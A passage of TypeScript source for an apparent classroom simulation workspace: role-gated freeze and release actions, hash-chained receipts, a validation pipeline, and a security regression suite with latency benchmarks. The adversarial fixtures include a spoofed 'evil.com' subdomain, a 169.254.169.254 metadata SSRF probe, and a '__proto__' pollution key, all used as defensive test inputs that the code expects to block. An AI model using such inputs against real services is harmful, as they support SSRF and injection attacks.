      ruleId: 'UNKNOWN_WORKSPACE_ACTION',
      message: 'Unsupported workspace action.',
    };
  }

  setFreezeState(
    workspaceId: string,
    actorBoxId: string,
    frozen: boolean,
    eStopHalted: boolean,
  ): WorkspaceActionResult {
    const record = this.workspaces.get(workspaceId);
    if (!record) {
      return {
        ok: false,
        httpStatus: 404,
        decision: 'BLOCK',
        ruleId: 'WORKSPACE_NOT_FOUND',
        message: `Workspace ${workspaceId} not found.`,
      };
    }
    const actor = record.participants.find((p) => p.boxId === actorBoxId);
    if (!actor) {
      return {
        ok: false,
        httpStatus: 403,
        decision: 'BLOCK',
        ruleId: 'UNKNOWN_PARTICIPANT_BOX',
        message: 'Unknown participant box.',
      };
    }
    if (eStopHalted) {
      return {
        ok: false,
        httpStatus: 423,
        decision: 'HALT',
        ruleId: 'ESTOP_LOCK_ACTIVE',
        message: 'Global E-Stop is active (HTTP 423).',
      };
    }
    if (!actor.canFreeze) {
      actor.blockedCount += 1;
      const receipt = this.appendReceipt(
        record,
        actor.boxId,
        actor.role,
        actor.boxId,
        'freeze_toggle',
        'BLOCK',
        403,
        'ROLE_FREEZE_UNAUTHORIZED',
        `Denied freeze toggle from non-authority role ${actor.role}.`,
      );
      return {
        ok: false,
        httpStatus: 403,
        decision: 'BLOCK',
        ruleId: 'ROLE_FREEZE_UNAUTHORIZED',
        message: `Only Teacher or Project Lead can freeze/resume the session (blocked ${actor.role}).`,
        workspace: this.cloneRecord(record),
        receipt,
      };
    }

    record.frozen = Boolean(frozen);
    record.systemEpoch += 1;
    actor.actionCount += 1;
    actor.lastActionIso = new Date().toISOString();

    const receipt = this.appendReceipt(
      record,
      actor.boxId,
      actor.role,
      'all-participants',
      record.frozen ? 'session_freeze' : 'session_resume',
      record.frozen ? 'HALT' : 'ALLOW',
      record.frozen ? 423 : 200,
      record.frozen ? 'AUTHORITY_FREEZE_ENGAGED' : 'AUTHORITY_FREEZE_CLEARED',
      `${actor.label} ${record.frozen ? 'FROZE all participant boxes (HTTP 423)' : 'RESUMED participant boxes'}.`,
    );

    return {
      ok: true,
      httpStatus: 200,
      decision: record.frozen ? 'HALT' : 'ALLOW',
      ruleId: receipt.ruleId,
      message: record.frozen
        ? 'Session frozen (HTTP 423 active on participant edits).'
        : 'Session resumed for participant edits.',
      workspace: this.cloneRecord(record),
      receipt,
    };
  }

  approveReleaseOrReview(
    workspaceId: string,
    actorBoxId: string,
    note: string,
    eStopHalted: boolean,
  ): WorkspaceActionResult {
    const record = this.workspaces.get(workspaceId);
    if (!record) {
      return {
        ok: false,
        httpStatus: 404,
        decision: 'BLOCK',
        ruleId: 'WORKSPACE_NOT_FOUND',
        message: `Workspace ${workspaceId} not found.`,
      };
    }
    const actor = record.participants.find((p) => p.boxId === actorBoxId);
    if (!actor || !actor.canApproveRelease) {
      if (actor) actor.blockedCount += 1;
      const receipt = actor
        ? this.appendReceipt(
            record,
            actor.boxId,
            actor.role,
            actor.boxId,
            'approve_release',
            'BLOCK',
            403,
            'ROLE_RELEASE_UNAUTHORIZED',
            `Unauthorized release/review approval attempted by ${actor.role}.`,
          )
        : undefined;
      return {
        ok: false,
        httpStatus: 403,
        decision: 'BLOCK',
        ruleId: 'ROLE_RELEASE_UNAUTHORIZED',
        message: 'Only the Teacher or Project Lead can approve review/release.',
        workspace: this.cloneRecord(record),
        receipt,
      };
    }
    if (eStopHalted) {
      return {
        ok: false,
        httpStatus: 423,
        decision: 'HALT',
        ruleId: 'ESTOP_LOCK_ACTIVE',
        message: 'Global E-Stop is active (HTTP 423).',
      };
    }

    const chainOk = verifyWorkspaceReceiptChain(record.receipts);
    if (!chainOk) {
      return {
        ok: false,
        httpStatus: 409,
        decision: 'BLOCK',
        ruleId: 'RECEIPT_CHAIN_INTEGRITY_FAILED',
        message: 'Cannot approve release: RFC-8785 receipt chain failed verification.',
      };
    }

    const cleanNote =
      typeof note === 'string' && note.trim().length > 0
        ? note.trim().slice(0, 240)
        : record.edition === 'classroom'
          ? 'Teacher verified all student boxes and chained receipts.'
          : 'Project Lead approved governed simulation release.';

    record.released = true;
    record.releaseNote = cleanNote;
    record.systemEpoch += 1;
    actor.actionCount += 1;
    actor.lastActionIso = new Date().toISOString();

    const receipt = this.appendReceipt(
      record,
      actor.boxId,
      actor.role,
      'workspace-release',
      'approve_release',
      'ALLOW',
      200,
      'RELEASE_SEALED_VERIFIED',
      `${actor.label} sealed ${record.edition === 'classroom' ? 'grading review' : 'release'}: ${cleanNote}`,
    );

    return {
      ok: true,
      httpStatus: 200,
      decision: 'ALLOW',
      ruleId: 'RELEASE_SEALED_VERIFIED',
      message: cleanNote,
      workspace: this.cloneRecord(record),
      receipt,
    };
  }

  private appendReceipt(
    record: ConnectedWorkspaceRecord,
    actorBoxId: string,
    actorRole: ParticipantRole,
    targetBoxId: string,
    action: string,
    decision: GateDecision,
    httpStatus: number,
    ruleId: string,
    detail: string,
  ): WorkspaceReceipt {
    const timestampIso = new Date().toISOString();
    const index = record.receipts.length + 1;
    const previousReceiptDigest =
      record.receipts.length > 0
        ? record.receipts[record.receipts.length - 1].receiptDigest
        : 'GENESIS_WORKSPACE_CHAIN';
    const receiptDigest = computeRfc8785Digest({
      index,
      workspaceId: record.workspaceId,
      actorBoxId,
      actorRole,
      targetBoxId,
      action,
      decision,
      httpStatus,
      ruleId,
      detail,
      previousReceiptDigest,
      timestampIso,
    });
    const receipt: WorkspaceReceipt = {
      index,
      workspaceId: record.workspaceId,
      actorBoxId,
      actorRole,
      targetBoxId,
      action,
      decision,
      httpStatus,
      ruleId,
      detail,
      previousReceiptDigest,
      receiptDigest,
      timestampIso,
    };
    record.receipts.push(receipt);
    record.receiptChainValid = verifyWorkspaceReceiptChain(record.receipts);
    record.updatedAtIso = timestampIso;
    return receipt;
  }

  private cloneRecord(record: ConnectedWorkspaceRecord): ConnectedWorkspaceRecord {
    return JSON.parse(JSON.stringify(record)) as ConnectedWorkspaceRecord;
  }
}

// ============================================================================
// 4-Stage Governed Action Pipeline & 24-Fixture Security Regression Suite
// ============================================================================

export interface GovernedActionFixture {
  id: string;
  label: string;
  expected: 'ALLOW' | 'BLOCK';
  payload: {
    workspaceId?: unknown;
    actorBoxId?: unknown;
    targetBoxId?: unknown;
    role?: unknown;
    action?: unknown;
    targetHost?: unknown;
    capabilities?: {readOnly?: boolean; mutate?: boolean; allowWebGL?: boolean};
    eStopActive?: boolean;
    frozen?: boolean;
    eCmd?: number;
    eSys?: number;
    paramName?: string;
    value?: number;
  };
}

export interface PipelineStageMetric {
  stage: string;
  avgLatencyUs: number;
  throughputOpsSec: number;
  p99LatencyUs: number;
}

export interface FixtureOutcome {
  id: string;
  label: string;
  expected: 'ALLOW' | 'BLOCK';
  actual: 'ALLOW' | 'BLOCK';
  passed: boolean;
  ruleId: string;
}

export interface GovernedActionBenchmarkReport {
  schema: 'veklom.governed.action.benchmark.v1';
  iterationsPerStage: number;
  commitDurabilityMode: 'in-memory-atomic-chain';
  commitDurabilityNote: string;
  stageAdditivityNote: string;
  securityScopeNote: string;
  stages: PipelineStageMetric[];
  fullGovernedLoop: PipelineStageMetric;
  securitySuite: {
    adversarialTotal: number;
    adversarialRejected: number;
    benignTotal: number;
    benignAllowed: number;
    allPassed: boolean;
    fixtures: FixtureOutcome[];
  };
  executedAtIso: string;
}

const ALLOWED_SURFACE_HOSTS = new Set(['veklom.app', 'studio.veklom.app', 'localhost']);

function stage1ValidateSchema(raw: unknown): {ok: boolean; ruleId: string} {
  if (!raw || typeof raw !== 'object' || Array.isArray(raw)) {
    return {ok: false, ruleId: 'SCHEMA_NOT_OBJECT'};
  }
  const obj = raw as Record<string, unknown>;
  for (const key of Object.keys(obj)) {
    if (PROTOTYPE_POLLUTION_KEYS.has(key)) {
      return {ok: false, ruleId: 'SCHEMA_PROTOTYPE_POLLUTION'};
    }
  }
  if (typeof obj.workspaceId !== 'string' || !sanitizeWorkspaceId(obj.workspaceId)) {
    return {ok: false, ruleId: 'SCHEMA_INVALID_WORKSPACE_ID'};
  }
  if (typeof obj.actorBoxId !== 'string' || obj.actorBoxId.trim().length < 2) {
    return {ok: false, ruleId: 'SCHEMA_INVALID_ACTOR'};
  }
  if (typeof obj.action !== 'string' || obj.action.trim().length < 2) {
    return {ok: false, ruleId: 'SCHEMA_INVALID_ACTION'};
  }
  if (obj.paramName !== undefined) {
    if (typeof obj.paramName !== 'string' || PROTOTYPE_POLLUTION_KEYS.has(obj.paramName)) {
      return {ok: false, ruleId: 'SCHEMA_INVALID_PARAM_KEY'};
    }
  }
  if (obj.value !== undefined && (typeof obj.value !== 'number' || !Number.isFinite(obj.value))) {
    return {ok: false, ruleId: 'SCHEMA_NON_FINITE_VALUE'};
  }
  return {ok: true, ruleId: 'SCHEMA_OK'};
}

function stage2AuthorityCascade(p: GovernedActionFixture['payload']): {ok: boolean; ruleId: string} {
  if (p.eStopActive) return {ok: false, ruleId: 'ESTOP_LOCK_423'};
  if (typeof p.eCmd === 'number' && typeof p.eSys === 'number' && p.eCmd <= p.eSys) {
    return {ok: false, ruleId: 'EPOCH_REPLAY_STALE_423'};
  }
  const role = typeof p.role === 'string' ? p.role : '';
  const isAuthority = role === 'teacher' || role === 'project-lead';
  if (p.frozen && !isAuthority) {
    return {ok: false, ruleId: 'SESSION_FROZEN_423'};
  }
  if (p.action === 'freeze_session' && !isAuthority) {
    return {ok: false, ruleId: 'ROLE_FREEZE_DENY_403'};
  }
  if (p.targetBoxId && p.targetBoxId !== p.actorBoxId && !isAuthority) {
    return {ok: false, ruleId: 'CROSS_BOX_TAMPER_403'};
  }
  if (p.paramName === 'gravity' && typeof p.value === 'number' && (p.value < 0.5 || p.value > 25)) {
    return {ok: false, ruleId: 'PARAM_BOUNDS_DENY_403'};
  }
  return {ok: true, ruleId: 'AUTHORITY_ALLOW'};
}

function stage3SelectSurface(p: GovernedActionFixture['payload']): {
  ok: boolean;
  surface: 'p5-sandbox' | 'webglu-3d' | 'none';
  ruleId: string;
} {
  if (p.capabilities?.readOnly && p.capabilities?.mutate) {
    return {ok: false, surface: 'none', ruleId: 'CONTRADICTORY_CAPABILITY_HINTS'};
  }
  const hostRaw = typeof p.targetHost === 'string' ? p.targetHost : 'veklom.app';
  // Reject Unicode whitespace, zero-width chars, non-ASCII homoglyphs, or spoofed subdomains
  if (/[\s\u00A0\u200B-\u200D\uFEFF]/.test(hostRaw) || /[^\x20-\x7E]/.test(hostRaw)) {
    return {ok: false, surface: 'none', ruleId: 'UNICODE_HOST_SPOOF_BLOCK'};
  }
  const normalized = hostRaw.toLowerCase();
  if (
    normalized.startsWith('169.254.') ||
    normalized.startsWith('127.') ||
    normalized.startsWith('10.') ||
    normalized.includes('..')
  ) {
    return {ok: false, surface: 'none', ruleId: 'PRIVATE_CIDR_SSRF_BLOCK'};
  }
  if (!ALLOWED_SURFACE_HOSTS.has(normalized)) {
    return {ok: false, surface: 'none', ruleId: 'SPOOFED_SUBDOMAIN_BLOCK'};
  }
  return {
    ok: true,
    surface: p.capabilities?.allowWebGL ? 'webglu-3d' : 'p5-sandbox',
    ruleId: 'SURFACE_ROUTED_OK',
  };
}

function stage4CommitEscrowReceipt(
  payload: GovernedActionFixture['payload'],
  decision: 'ALLOW' | 'BLOCK',
  ruleId: string,
  prevDigest: string,
): string {
  return computeRfc8785Digest({
    workspaceId: payload.workspaceId ?? 'invalid',
    actorBoxId: payload.actorBoxId ?? 'unknown',
    action: payload.action ?? 'none',
    decision,
    ruleId,
    prevDigest,
  });
}

export function evaluateGovernedActionPipeline(
  payload: GovernedActionFixture['payload'],
  prevDigest = 'GENESIS',
): {decision: 'ALLOW' | 'BLOCK'; ruleId: string; surface: string; receiptDigest: string} {
  const s1 = stage1ValidateSchema(payload);
  if (!s1.ok) {
    const digest = stage4CommitEscrowReceipt(payload, 'BLOCK', s1.ruleId, prevDigest);
    return {decision: 'BLOCK', ruleId: s1.ruleId, surface: 'none', receiptDigest: digest};
  }
  const s2 = stage2AuthorityCascade(payload);
  if (!s2.ok) {
    const digest = stage4CommitEscrowReceipt(payload, 'BLOCK', s2.ruleId, prevDigest);
    return {decision: 'BLOCK', ruleId: s2.ruleId, surface: 'none', receiptDigest: digest};
  }
  const s3 = stage3SelectSurface(payload);
  if (!s3.ok) {
    const digest = stage4CommitEscrowReceipt(payload, 'BLOCK', s3.ruleId, prevDigest);
    return {decision: 'BLOCK', ruleId: s3.ruleId, surface: 'none', receiptDigest: digest};
  }
  const digest = stage4CommitEscrowReceipt(payload, 'ALLOW', s3.ruleId, prevDigest);
  return {decision: 'ALLOW', ruleId: s3.ruleId, surface: s3.surface, receiptDigest: digest};
}

export const GOVERNED_ACTION_24_FIXTURES: readonly GovernedActionFixture[] = Object.freeze([
  // 12 Adversarial Fixtures
  {
    id: 'ADV-01',
    label: 'Spoofed subdomain (veklom.app.evil.com)',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      role: 'student',
      action: 'tune_param',
      targetHost: 'veklom.app.evil.com',
    },
  },
  {
    id: 'ADV-02',
    label: 'Unicode NBSP spacing in target host',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      role: 'student',
      action: 'tune_param',
      targetHost: 'veklom\u00A0.app',
    },
  },
  {
    id: 'ADV-03',
    label: 'Contradictory capability hints (readOnly + mutate)',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      role: 'student',
      action: 'tune_param',
      targetHost: 'veklom.app',
      capabilities: {readOnly: true, mutate: true},
    },
  },
  {
    id: 'ADV-04',
    label: 'Active Emergency-Stop lock (HTTP 423)',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'teacher-box',
      role: 'teacher',
      action: 'tune_param',
      targetHost: 'veklom.app',
      eStopActive: true,
    },
  },
  {
    id: 'ADV-05',
    label: 'Schema rejection (missing workspaceId)',
    expected: 'BLOCK',
    payload: {
      actorBoxId: 'student-a',
      role: 'student',
      action: 'tune_param',
    },
  },
  {
    id: 'ADV-06',
    label: 'Stale / replayed epoch command (eCmd <= eSys)',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'teacher-box',
      role: 'teacher',
      action: 'tune_param',
      targetHost: 'veklom.app',
      eCmd: 4,
      eSys: 5,
    },
  },
  {
    id: 'ADV-07',
    label: 'Prototype pollution parameter key (__proto__)',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      role: 'student',
      action: 'tune_param',
      paramName: '__proto__',
      value: 1,
    },
  },
  {
    id: 'ADV-08',
    label: 'Private metadata CIDR SSRF probe (169.254.169.254)',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      role: 'student',
      action: 'tune_param',
      targetHost: '169.254.169.254',
    },
  },
  {
    id: 'ADV-09',
    label: 'Cross-box student tamper (student-a -> student-b)',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      targetBoxId: 'student-b',
      role: 'student',
      action: 'tune_param',
      targetHost: 'veklom.app',
    },
  },
  {
    id: 'ADV-10',
    label: 'Student mutation during Teacher Freeze (HTTP 423)',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      role: 'student',
      action: 'tune_param',
      frozen: true,
      targetHost: 'veklom.app',
    },
  },
  {
    id: 'ADV-11',
    label: 'Out-of-bounds physics parameter (gravity=999)',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      role: 'student',
      action: 'tune_param',
      paramName: 'gravity',
      value: 999,
      targetHost: 'veklom.app',
    },
  },
  {
    id: 'ADV-12',
    label: 'Unauthorized student session freeze attempt',
    expected: 'BLOCK',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      role: 'student',
      action: 'freeze_session',
      targetHost: 'veklom.app',
    },
  },

  // 12 Benign Fixtures
  {
    id: 'BEN-01',
    label: 'Student A tunes Earth gravity (9.8)',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      targetBoxId: 'student-a',
      role: 'student',
      action: 'tune_param',
      paramName: 'gravity',
      value: 9.8,
      targetHost: 'veklom.app',
    },
  },
  {
    id: 'BEN-02',
    label: 'Student B tunes Moon gravity (1.6)',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-b',
      targetBoxId: 'student-b',
      role: 'student',
      action: 'tune_param',
      paramName: 'gravity',
      value: 1.6,
      targetHost: 'veklom.app',
    },
  },
  {
    id: 'BEN-03',
    label: 'Student A submits physics observation',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-a',
      role: 'student',
      action: 'submit_observation',
      targetHost: 'veklom.app',
    },
  },
  {
    id: 'BEN-04',
    label: 'Teacher inspects Student A box under oversight',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'teacher-box',
      targetBoxId: 'student-a',
      role: 'teacher',
      action: 'read_private_box',
      targetHost: 'studio.veklom.app',
      capabilities: {readOnly: true, mutate: false},
    },
  },
  {
    id: 'BEN-05',
    label: 'Teacher freezes classroom session',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'teacher-box',
      role: 'teacher',
      action: 'freeze_session',
      targetHost: 'veklom.app',
      eCmd: 6,
      eSys: 5,
    },
  },
  {
    id: 'BEN-06',
    label: 'Project Lead approves simulation release',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-TEAM-01',
      actorBoxId: 'lead-box',
      role: 'project-lead',
      action: 'approve_release',
      targetHost: 'veklom.app',
      eCmd: 10,
      eSys: 9,
    },
  },
  {
    id: 'BEN-07',
    label: 'Simulation Engineer tunes damping on own box',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-TEAM-01',
      actorBoxId: 'sim-eng-box',
      targetBoxId: 'sim-eng-box',
      role: 'simulation-engineer',
      action: 'tune_param',
      paramName: 'damping',
      value: 0.88,
      targetHost: 'studio.veklom.app',
    },
  },
  {
    id: 'BEN-08',
    label: 'Verification Engineer routes to WebGLU 3D surface',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-TEAM-01',
      actorBoxId: 'verify-eng-box',
      targetBoxId: 'verify-eng-box',
      role: 'verification-engineer',
      action: 'verify_stage',
      targetHost: 'veklom.app',
      capabilities: {allowWebGL: true, mutate: true},
    },
  },
  {
    id: 'BEN-09',
    label: 'Localhost creator tests arcade dodge game',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-LOCAL-01',
      actorBoxId: 'creator-box',
      role: 'project-lead',
      action: 'tune_param',
      paramName: 'shipSpeed',
      value: 0.18,
      targetHost: 'localhost',
    },
  },
  {
    id: 'BEN-10',
    label: 'Teacher adjusts gravity even while student edits frozen',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'teacher-box',
      role: 'teacher',
      action: 'tune_param',
      paramName: 'gravity',
      value: 24.8,
      frozen: true,
      targetHost: 'veklom.app',
    },
  },
  {
    id: 'BEN-11',
    label: 'Student B reads own isolated box state',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'WS-01',
      actorBoxId: 'student-b',
      targetBoxId: 'student-b',
      role: 'student',
      action: 'read_private_box',
      targetHost: 'veklom.app',
      capabilities: {readOnly: true},
    },
  },
  {
    id: 'BEN-12',
    label: 'Copilot MCP runs governed session verify',
    expected: 'ALLOW',
    payload: {
      workspaceId: 'VEKLOM-UNIFIED-SESSION-001',
      actorBoxId: 'copilot-mcp',
      role: 'teacher',
      action: 'session_verify',
      targetHost: 'veklom.app',
      eCmd: 2,
      eSys: 1,
    },
  },
]);

function summarizeLatencySamples(stage: string, samplesUs: number[]): PipelineStageMetric {
  const sorted = [...samplesUs].sort((a, b) => a - b);
  const sum = sorted.reduce((acc, v) => acc + v, 0);
  const avg = Math.max(0.05, sum / Math.max(1, sorted.length));
  const p99 = sorted[Math.min(sorted.length - 1, Math.floor(sorted.length * 0.99))] || avg;
  return {
    stage,
    avgLatencyUs: Number(avg.toFixed(2)),
    throughputOpsSec: Math.round(1_000_000 / avg),
    p99LatencyUs: Number(p99.toFixed(2)),
  };
}

export function runGovernedActionBenchmark(iterations = 250): GovernedActionBenchmarkReport {
  const safeIters = Math.max(50, Math.min(2000, Math.floor(iterations)));
  const samplePayload = GOVERNED_ACTION_24_FIXTURES[12].payload; // BEN-01

  const s1Samples: number[] = [];
  const s2Samples: number[] = [];
  const s3Samples: number[] = [];
  const s4Samples: number[] = [];
  const fullSamples: number[] = [];

  // Warmup for JIT stability
  for (let i = 0; i < 40; i++) {
    evaluateGovernedActionPipeline(samplePayload, 'WARMUP');
  }

  let prev = 'GENESIS_BENCH';
  for (let i = 0; i < safeIters; i++) {
    let t0 = nowUs();
    stage1ValidateSchema(samplePayload);
    s1Samples.push(Math.max(0.05, nowUs() - t0));

    t0 = nowUs();
    stage2AuthorityCascade(samplePayload);
    s2Samples.push(Math.max(0.05, nowUs() - t0));

    t0 = nowUs();
    stage3SelectSurface(samplePayload);
    s3Samples.push(Math.max(0.05, nowUs() - t0));

    t0 = nowUs();
    prev = stage4CommitEscrowReceipt(samplePayload, 'ALLOW', 'SURFACE_ROUTED_OK', prev);
    s4Samples.push(Math.max(0.05, nowUs() - t0));

    t0 = nowUs();
    const res = evaluateGovernedActionPipeline(samplePayload, prev);
    prev = res.receiptDigest;
    fullSamples.push(Math.max(0.05, nowUs() - t0));
  }

  // Run 24-Fixture Security Regression Suite (12 adversarial + 12 benign)
  const fixtures: FixtureOutcome[] = [];
  let adversarialRejected = 0;
  let benignAllowed = 0;

  for (const fx of GOVERNED_ACTION_24_FIXTURES) {
    const out = evaluateGovernedActionPipeline(fx.payload, prev);
    prev = out.receiptDigest;
    const passed = out.decision === fx.expected;
    if (fx.expected === 'BLOCK' && out.decision === 'BLOCK') adversarialRejected += 1;
    if (fx.expected === 'ALLOW' && out.decision === 'ALLOW') benignAllowed += 1;
    fixtures.push({
      id: fx.id,
      label: fx.label,
      expected: fx.expected,
      actual: out.decision,
      passed,
      ruleId: out.ruleId,
    });
  }

  return {
    schema: 'veklom.governed.action.benchmark.v1',
    iterationsPerStage: safeIters,
    commitDurabilityMode: 'in-memory-atomic-chain',
    commitDurabilityNote:
      'Escrow receipt commit measures in-process RFC-8785 canonicalization, SHA-256 hashing, and in-memory chain append—not synchronous durable disk fsync or remote Firestore write latency.',
    stageAdditivityNote:
      'Stage averages are measured independently and do not sum linearly to the combined Full Governed Loop due to warm CPU caches, V8 JIT inlining, shared memory access, and timer overhead.',
    securityScopeNote:
      '12/12 adversarial + 12/12 benign establishes a repeatable regression baseline for the defined fixture suite, not universal attack prevention.',
    stages: [
      summarizeLatencySamples('Schema validation', s1Samples),
      summarizeLatencySamples('Authority cascade', s2Samples),
      summarizeLatencySamples('Surface selection', s3Samples),
      summarizeLatencySamples('Escrow receipt (in-memory)', s4Samples),
    ],
    fullGovernedLoop: summarizeLatencySamples('Full governed loop', fullSamples),
    securitySuite: {
      adversarialTotal: 12,
      adversarialRejected,
      benignTotal: 12,
      benignAllowed,
      allPassed: adversarialRejected === 12 && benignAllowed === 12,
      fixtures,
    },
    executedAtIso: new Date().toISOString(),
  };
}

// ============================================================================
// VEKLOM-CONCURRENT-GOVERNANCE-001: Multi-Workspace Concurrency Benchmark
// ============================================================================

export interface ConcurrentTierResult {
  benchmarkId: typeof CONCURRENT_BENCHMARK_ID;
  clientCount: number;
  scenarioLabel: string;
  totalActions: number;
  authorizedActions: number;
  unauthorizedProbes: number;
  avgLatencyUs: number;
  p95LatencyUs: number;
  p99LatencyUs: number;
  throughputOpsSec: number;
  authCorrectnessPct: number;
  receiptCompletenessPct: number;
  crossSessionLeaks: number;
  disconnectRecoveryPassed: boolean;
  memoryDeltaMb: number;
  verdict: 'PASS' | 'FAIL';
  claimsBoundary: string;
  executedAtIso: string;
}

export interface ConcurrentGovernanceMatrixReport {
  schema: 'veklom.concurrent.governance.matrix.v1';
  benchmarkId: typeof CONCURRENT_BENCHMARK_ID;
  tiers: ConcurrentTierResult[];
  allTiersPassed: boolean;
  claimsBoundary: string;
  executedAtIso: string;
}

function getScenarioLabel(clientCount: number): string {
  if (clientCount <= 1) return 'Individual Creator (1 Box)';
  if (clientCount <= 5) return `Small Team (${clientCount} Boxes)`;
  if (clientCount <= 35) return `Classroom (${clientCount} Concurrent Student Boxes + Teacher)`;
  if (clientCount <= 120) return `Department (${clientCount} Concurrent Boxes)`;
  return `Enterprise Simulation (${clientCount} Concurrent Boxes)`;
}

/**
 * Runs VEKLOM-CONCURRENT-GOVERNANCE-001 in-process across `clientCount` isolated boxes:
 * - Spawns 1 authority coordinator + N isolated participant boxes
 * - Executes authorized parameter tunes + observations across all N boxes
 * - Injects cross-session unauthorized tamper/read probes between distinct boxes (must yield 0 leaks)
 * - Simulates a participant disconnect & reconnect recovery verifying receipt chain continuity
 * - Verifies 100% chained RFC-8785 receipt integrity across the entire session
 */
export function runConcurrentGovernanceBenchmark(clientCount: number): ConcurrentTierResult {
  const safeClients = Math.max(1, Math.min(250, Math.floor(clientCount)));
  const memBefore =
    typeof process !== 'undefined' && typeof process.memoryUsage === 'function'
      ? process.memoryUsage().heapUsed
      : 0;

  // Build isolated N-box workspace registry directly for clean scaling
  const boxes = new Map<
    string,
    {boxId: string; role: ParticipantRole; gravity: number; connected: boolean; edits: number}
  >();
  boxes.set('authority-0', {
    boxId: 'authority-0',
    role: 'teacher',
    gravity: 9.8,
    connected: true,
    edits: 0,
  });
  for (let i = 1; i <= safeClients; i++) {
    boxes.set(`client-${i}`, {
      boxId: `client-${i}`,
      role: 'student',
      gravity: 9.8,
      connected: true,
      edits: 0,
    });
  }

  const latenciesUs: number[] = [];
  const receipts: WorkspaceReceipt[] = [];
  let prevDigest = 'GENESIS_WORKSPACE_CHAIN';
  let expectedDecisionsMatched = 0;
  let totalDecisions = 0;
  let crossSessionLeaks = 0;
  let authorizedActions = 0;
  let unauthorizedProbes = 0;

  const commitReceipt = (
    actorBoxId: string,
    actorRole: ParticipantRole,
    targetBoxId: string,
    action: string,
    decision: GateDecision,
    httpStatus: number,
    ruleId: string,
    detail: string,
  ) => {
    const timestampIso = new Date().toISOString();
    const index = receipts.length + 1;
    const receiptDigest = computeRfc8785Digest({
      index,
      workspaceId: `CONCURRENT-${safeClients}`,
      actorBoxId,
      actorRole,
      targetBoxId,
      action,
      decision,
      httpStatus,
      ruleId,
      detail,
      previousReceiptDigest: prevDigest,
      timestampIso,
    });
    receipts.push({
      index,
      workspaceId: `CONCURRENT-${safeClients}`,
      actorBoxId,
      actorRole,
      targetBoxId,
      action,
      decision,
      httpStatus,
      ruleId,
      detail,
      previousReceiptDigest: prevDigest,
      receiptDigest,
      timestampIso,
    });
    prevDigest = receiptDigest;
  };

  // Phase 1: Concurrent authorized mutations across all N clients (2 ops per client)
  for (let round = 0; round < 2; round++) {
    for (let i = 1; i <= safeClients; i++) {
      const boxId = `client-${i}`;
      const targetGravity = Number((1.6 + ((i + round * 3) % 20)).toFixed(1));
      const t0 = nowUs();
      const pipe = evaluateGovernedActionPipeline(
        {
          workspaceId: `CONCURRENT-${safeClients}`,
          actorBoxId: boxId,
          targetBoxId: boxId,
          role: 'student',
          action: 'tune_param',
          paramName: 'gravity',
          value: targetGravity,
          targetHost: 'veklom.app',
        },
        prevDigest,
      );
      if (pipe.decision === 'ALLOW') {
        const box = boxes.get(boxId)!;
        box.gravity = targetGravity;
        box.edits += 1;
        expectedDecisionsMatched += 1;
      }
      commitReceipt(
        boxId,
        'student',
        boxId,
        'tune_param',
        pipe.decision,
        pipe.decision === 'ALLOW' ? 200 : 403,
        pipe.ruleId,
        `gravity=${targetGravity}`,
      );
      latenciesUs.push(Math.max(0.05, nowUs() - t0));
      authorizedActions += 1;
      totalDecisions += 1;
    }
  }

  // Phase 2: Cross-session isolation probes (each client attempts to tamper with a neighbor)
  const probeCount = safeClients === 1 ? 1 : safeClients;
  for (let i = 1; i <= probeCount; i++) {
    const actorId = `client-${i}`;
    const victimId = safeClients === 1 ? 'authority-0' : `client-${(i % safeClients) + 1}`;
    const victimBefore = boxes.get(victimId)!.gravity;
    const t0 = nowUs();
    const pipe = evaluateGovernedActionPipeline(
      {
        workspaceId: `CONCURRENT-${safeClients}`,
        actorBoxId: actorId,
        targetBoxId: victimId,
        role: 'student',
        action: 'tune_param',
        paramName: 'gravity',
        value: 19.5,
        targetHost: 'veklom.app',
      },
      prevDigest,
    );
    if (pipe.decision === 'BLOCK') {
      expectedDecisionsMatched += 1;
    } else {
      crossSessionLeaks += 1;
    }
    if (boxes.get(victimId)!.gravity !== victimBefore) {
      crossSessionLeaks += 1;
    }
    commitReceipt(
      actorId,
      'student',
      victimId,
      'cross_box_probe',
      pipe.decision,
      pipe.decision === 'BLOCK' ? 403 : 200,
      pipe.ruleId,
      `isolation_probe:${actorId}->${victimId}`,
    );
    latenciesUs.push(Math.max(0.05, nowUs() - t0));
    unauthorizedProbes += 1;
    totalDecisions += 1;
  }

  // Phase 3: Disconnect / Reconnect Recovery Check on client-1
  const probeBox = boxes.get('client-1')!;
  const savedGravity = probeBox.gravity;
  probeBox.connected = false;
  probeBox.connected = true;
  const reconnectPipe = evaluateGovernedActionPipeline(
    {
      workspaceId: `CONCURRENT-${safeClients}`,
      actorBoxId: 'client-1',
      targetBoxId: 'client-1',
      role: 'student',
      action: 'read_private_box',
      targetHost: 'veklom.app',
    },
    prevDigest,
  );
